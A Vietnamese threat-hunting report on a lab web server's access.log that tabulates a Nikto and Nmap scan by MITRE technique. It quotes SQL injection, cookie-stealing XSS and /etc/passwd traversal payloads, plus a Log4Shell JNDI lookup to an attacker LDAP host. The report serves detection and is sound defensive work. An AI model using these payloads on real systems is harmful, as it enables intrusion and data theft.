# Báo cáo săn tìm trên access.log

- Số request: **66** · IP khác nhau: **1**
- Khoảng thời gian: 03/12/2026 20:59:53 → 21:05:18 (UTC)

## Truy vấn 1 — IP nào gửi nhiều request / nhiều lỗi nhất?

| IP | Request | Tỉ lệ 4xx | Số đường dẫn khác nhau | User-Agent phổ biến |
|---|---|---|---|---|
| 172.22.0.2 | 66 | 85% | 29 | Mozilla/5.0 (Nikto/2.5.0) |

## Truy vấn 2 — User-Agent của công cụ quét

- `172.22.0.2` dùng `Mozilla/5.0 (Nikto/2.5.0)`: 40 request
- `172.22.0.2` dùng `Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)`: 8 request

## Truy vấn 3 — Payload tấn công trong URL

| Thời điểm | IP | Loại | MITRE | Mã trả về | URL |
|---|---|---|---|---|---|
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/.env` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/.git/config` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/wp-login.php` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/phpmyadmin` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/backup.zip` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/actuator/env` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/.htpasswd` |
| 20:59:58 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/db.sql` |
| 20:59:59 | 172.22.0.2 | SQL Injection | T1190 | 404 | `/index.html?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--` |
| 20:59:59 | 172.22.0.2 | SQL Injection | T1190 | 404 | `/index.html?id=1%20AND%201=1%20UNION%20SELECT%20null,version()--` |
| 20:59:59 | 172.22.0.2 | Cross-Site Scripting | T1059.007 | 404 | `/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E` |
| 20:59:59 | 172.22.0.2 | Path Traversal / LFI | T1083 | 404 | `/download?file=../../../../etc/passwd` |
| 20:59:59 | 172.22.0.2 | Log4Shell | T1190 | 200 | `/?x=${jndi:ldap://kali:1389/a}` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/.env` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/.git/config` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/wp-login.php` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/phpmyadmin` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/backup.zip` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/actuator/env` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/.htpasswd` |
| 21:05:18 | 172.22.0.2 | Dò file nhạy cảm | T1595.003 | 404 | `/db.sql` |
| 21:05:18 | 172.22.0.2 | SQL Injection | T1190 | 404 | `/index.html?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--` |
| 21:05:18 | 172.22.0.2 | SQL Injection | T1190 | 404 | `/index.html?id=1%20AND%201=1%20UNION%20SELECT%20null,version()--` |
| 21:05:18 | 172.22.0.2 | Cross-Site Scripting | T1059.007 | 404 | `/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E` |
| 21:05:18 | 172.22.0.2 | Path Traversal / LFI | T1083 | 404 | `/download?file=../../../../etc/passwd` |
| 21:05:18 | 172.22.0.2 | Log4Shell | T1190 | 200 | `/?x=${jndi:ldap://kali:1389/a}` |

## Truy vấn 4 — Request tấn công nào được trả 200 (cần kiểm tra kỹ)?

- 20:59:59 172.22.0.2 `/?x=${jndi:ldap://kali:1389/a}` → 200, 615 byte
- 21:05:18 172.22.0.2 `/?x=${jndi:ldap://kali:1389/a}` → 200, 615 byte

## Kết quả theo loại

| Loại | Số request |
|---|---|
| Dò file nhạy cảm | 16 |
| SQL Injection | 4 |
| Cross-Site Scripting | 2 |
| Path Traversal / LFI | 2 |
| Log4Shell | 2 |
